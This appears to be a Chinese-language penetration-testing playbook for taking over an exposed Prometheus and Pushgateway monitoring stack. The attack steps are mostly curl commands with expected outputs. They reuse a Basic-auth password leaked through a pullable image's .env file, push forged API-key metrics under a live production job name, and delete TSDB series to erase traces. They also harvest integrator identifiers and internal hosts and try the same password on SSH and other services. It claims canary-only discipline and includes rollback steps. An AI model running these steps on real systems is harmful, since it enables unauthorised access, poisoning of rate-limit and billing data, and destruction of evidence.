# 公网 Prometheus + Pushgateway 监控面完全控制（Basic 口令复用 → 管理 API 全开 + 任意指标写入/删除）

> 本条是 kb#29017「同一口令只能读指标」的**写面升级版**。先按 29017 建立只读差分，再走本条。
> 若 `web.enable-admin-api=false`，本条整体不成立，退回只读测绘。

## 0. 适用面与前置
- 形态：`http://<IP>/prometheus/`（Prometheus，`web.route-prefix=/prometheus`）+ `http://<IP>/pushgateway/`（Pushgateway:9091），nginx 前置 Basic 鉴权。
- 口令来源**不是猜解**：私有镜像可匿名拉取，`/workspace/.env` 明写 `MONITORING_USERNAME` / `MONITORING_PASSWORD`；同一口令常被 nginx Basic 与后端共用（本例 25 字节明文，直接打开两条路径）。
- 必须直连：`curl --noproxy '*'` / `requests(trust_env=False)`。走平台 mitm 代理会得到 502/000/TLS EOF 的假阴性。
- 判据核心：**能不能写进去，且写进去后按在役生产 job 名查得回来**。HTTP 200 本身不算证据。

## 1. 差分基线（必做，排除公共可读 / 统一拦截）
```bash
IP=<TARGET_IP>; U=<MONITORING_USERNAME>; P=<MONITORING_PASSWORD>; B="http://$IP"

curl -sS --noproxy '*' -D - -o /dev/null "$B/pushgateway/api/v1/metrics"
# 期望 401 + WWW-Authenticate: Basic realm="Pushgateway - Authentication Required" + Server: nginx/x
curl -sS --noproxy '*' -D - -o /dev/null "$B/prometheus/-/healthy"      # 期望 401（nginx 层全覆盖）
curl -sS --noproxy '*' -u "$U:$P" -o /dev/null -w '%{http_code}\n' "$B/pushgateway/api/v1/metrics"  # 期望 200
```
只有 `Authorization` 头的差异决定 200/401，且两次 401 逐字节同构（含同一 realm），才构成完整鉴权差分。

## 2. 管理能力定性（三发）
```bash
curl -sS --noproxy '*' -u "$U:$P" "$B/prometheus/api/v1/status/flags" | python3 -m json.tool
# 关注四个键：
#   web.enable-admin-api  "true"  ⇒ delete_series / clean_tombstones / snapshot 全可用
#   web.enable-lifecycle  "true"  ⇒ POST /-/reload | /-/quit 可用（quit 属 DoS，禁止执行）
#   web.cors.origin       ".*"    ⇒ 任意源可跨域读（浏览器侧也可直读）
#   storage.tsdb.path / retention ⇒ TSDB 落点与保留期（决定能回溯多久的历史）

curl -sS --noproxy '*' -u "$U:$P" "$B/prometheus/api/v1/status/buildinfo"   # 版本指纹
curl -sS --noproxy '*' -u "$U:$P" "$B/prometheus/api/v1/status/config"      # prometheus.yml 全文（job 名、scrape_interval、honor_labels、target 列表）
curl -sS --noproxy '*' -u "$U:$P" "$B/prometheus/api/v1/targets"            # 内网 scrapeUrl → 容器名/端口线索
curl -sS --noproxy '*' -u "$U:$P" "$B/prometheus/api/v1/status/runtimeinfo"  # hostname / CWD / startTime
```
`status/config` 里 `basic_auth` 的密码会被 Prometheus 自身打码为 `<secret>`，不要指望从这里回读口令。

**命中判据**：`web.enable-admin-api=true`。若为 `false`，删系/快照面不成立，本条降级为只读 info-leak。

## 3. 写入取证（canary，绝不碰在役业务序列）
要点：① metric 名与 label 值必须是自建唯一值；② **URL 里的 job 段要照抄在役 job 名**，这样 `honor_labels=true` 才会把这批数据认成生产业务指标。

```bash
# 先确定在役 job 名：从 /api/v1/status/config 或 /pushgateway/metrics 的 job="..." 标签取
LIVE_JOB=<在役 job 名，例如 <svc>-production>
CANARY="artx_poison_probe_$(date +%s)"

printf '# TYPE api_key_requests_total counter\napi_key_requests_total{api_key="artx-poison-canary",endpoint="/v1/quotes/",method="POST",role="integrator",status_class="2xx",origin="none",referer="none",asn="unknown",country="XX"} 999999\n' \
| curl -sS --noproxy '*' -u "$U:$P" --data-binary @- -w '%{http_code}\n' \
    "$B/pushgateway/metrics/job/$LIVE_JOB/instance/$CANARY"
# 期望 200

curl -sS --noproxy '*' -u "$U:$P" "$B/pushgateway/metrics" | grep -n 'artx-poison-canary'
# 原样出现在 body 里（本例 420KB 级别 body 的第 77 行）

sleep 10   # scrape_interval 5s + honor_labels 生效
curl -sS --noproxy '*' -u "$U:$P" \
  "$B/prometheus/api/v1/query?query=api_key_requests_total%7Bapi_key%3D%22artx-poison-canary%22%7D"
# 成立判据：返回 metric 同时带 job="<在役 job>" 与 instance="<CANARY>"，value=999999
```

为什么这是 high 而不是 low：`api_key_requests_total` / `api_key_request_duration_seconds` 这类按 `api_key` 维度计量的序列，通常同时是**限流（429）判定、配额/计费、告警阈值**的数据源。写入面意味着可以：
- 刷高/压低任一 integrator 的计数 → 触发或绕过限流、扭曲计费配额；
- 伪造 5xx 比例与 provider 偏差 → 触发或压制告警；
- 配合第 4 节的删除能力 → 先污染再抹证。

## 4. 删除（抹证）能力
```bash
curl -sS --noproxy '*' -u "$U:$P" -X POST \
  "$B/prometheus/api/v1/admin/tsdb/delete_series?match[]=artx_canary_probe"      # 期望 204
curl -sS --noproxy '*' -u "$U:$P" -X POST "$B/prometheus/api/v1/admin/tsdb/clean_tombstones"   # 期望 204
# 复查：query 返回空 vector 才算生效
```
注意：`match[]` 会删掉匹配序列的**全部历史时间点**，只能用自建 canary 名，不能用业务 metric 名做验证。

## 5. 回滚（零残留，必须执行并复验）
```bash
curl -sS --noproxy '*' -u "$U:$P" -X DELETE "$B/pushgateway/metrics/job/$LIVE_JOB/instance/$CANARY"   # 202
curl -sS --noproxy '*' -u "$U:$P" -X POST "$B/prometheus/api/v1/admin/tsdb/delete_series?match[]=%7Bapi_key%3D%22artx-poison-canary%22%7D"  # 204
curl -sS --noproxy '*' -u "$U:$P" -X POST "$B/prometheus/api/v1/admin/tsdb/clean_tombstones"          # 204
curl -sS --noproxy '*' -u "$U:$P" "$B/prometheus/api/v1/query?query=artx_poison_probe" # 期望空 vector
curl -sS --noproxy '*' -u "$U:$P" "$B/pushgateway/metrics" | grep -c artx                        # 期望 0
```

## 6. 能力边界（收口，别夸大）
- `/-/reload`、`/-/quit` 对 GET 返回 405（需 POST）；`quit` 属 DoS，**不执行**。
- `/api/v1/alertmanagers` 为空、`status/config` 无 `remote_write` / `remote_read` / `federate` → **不能**借监控面把流量转发进内网。
- 整个面没有文件读写/上传 → 拿不到 shell、会话、隧道，也拿不到业务库。它能贡献的是**内网资产线索**（`status/targets` 里的容器名与端口，如 `<pushgateway>:9091`、`<prom-server>:9090`）与**情报**（第 7 节）。
- 因此定级 high 而非 critical：控制的是监控数据面，不是资金/订单数据面。

## 7. 从 TSDB 挖情报（30 天保留期，复用量最高的一段）
```bash
# 在役集成方名单
curl -sS --noproxy '*' -u "$U:$P" "$B/prometheus/api/v1/label/api_key/values"
# 其余可用标签一次性拉全
for L in endpoint provider origin referer job instance method status_class country asn; do
  echo "== $L"; curl -sS --noproxy '*' -u "$U:$P" "$B/prometheus/api/v1/label/$L/values"; echo
done
# 按 job 看流量分布（判断哪些环境真的活着）
curl -sS --noproxy '*' -u "$U:$P" "$B/prometheus/api/v1/query?query=sum%20by(job)(increase(api_key_requests_total%5B1d%5D))"
```
可产出：在役集成方/调用方标识、真实被调用的路由（比 fuzz 字典准得多）、供应商矩阵、外部 origin/referer 资产（→ 前端子域、staging、合作伙伴站）、内网容器名与端口、多环境存活状态。

**噪声警告**：指标里的 `/v1/admin/*`、`/v1/internal/*` 等高价值路由，很大比例是扫描器打出来的 403/404 噪声。引用前必须对真实 API 逐条抽验，用 401/403/429/404 四态区分「真未授权」与「路由不存在」。

## 8. 同口令横向复用（弱验证，每入口 ≤2 次，不做强度验证）
- **SSH 22**：先取 banner 判版本；用该口令试 1 次，若返回 `BadAuthenticationType: allowed types ['publickey']` ⇒ 无口令门，立刻停手。
- **日志后端（Loki 等）**：常见的 write-only token。`/loki/api/v1/labels|series|query_range` 全 401 `invalid scope requested`，而 `POST /loki/api/v1/push`（空 streams）204 ⇒ 能写伪日志但读不回，**无法外带**，别当泄露面用。
- **业务 API**：用第 7 节还原出的端点做零鉴权抽验；遇到 429 说明限流生效，停止加量。

## 9. 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 401 一直 401 | 口令来自旧镜像层（会轮换），重拉最新层取 .env；或 nginx Basic 与后端 Basic 是两套口令 |
| 502 / 000 / TLS EOF | 走了代理，必须 `--noproxy '*'` |
| flags 200 但 `web.enable-admin-api=false` | 只读面，不构成本条；退回 kb#29017 的 info-leak 结论 |
| PUT 返回 200，但 query 查不到 | job 名与在役 job 不一致，或目标 scrape 未开 `honor_labels`；去 `status/config` 对 job 名与 `honor_labels` |
| PUT 返回 404 | 路径少段：必须是 `/pushgateway/metrics/job/<job>/instance/<inst>`（带 `/metrics/`） |
| delete_series 405/404 | `web.enable-admin-api` 未开，或丢了 `/prometheus` 路由前缀 |
| delete 后还能查回 | 没执行 `clean_tombstones`，或 `match[]` 写错的序列名 |
| 200 但 body 是 HTML 登录页 | 打到的不是 Pushgateway，看 `WWW-Authenticate` realm 判定 |

## 10. 操作纪律
- 只写**自建 canary** 序列；job 名可照抄，但在役业务序列一律不读改删。
- 不 POST `/-/quit`、不 reload 生产配置、不做 snapshot 落盘。
- 每步留证：时间戳 + 完整请求 + 响应码/响应体，落盘 0600 并记 sha256。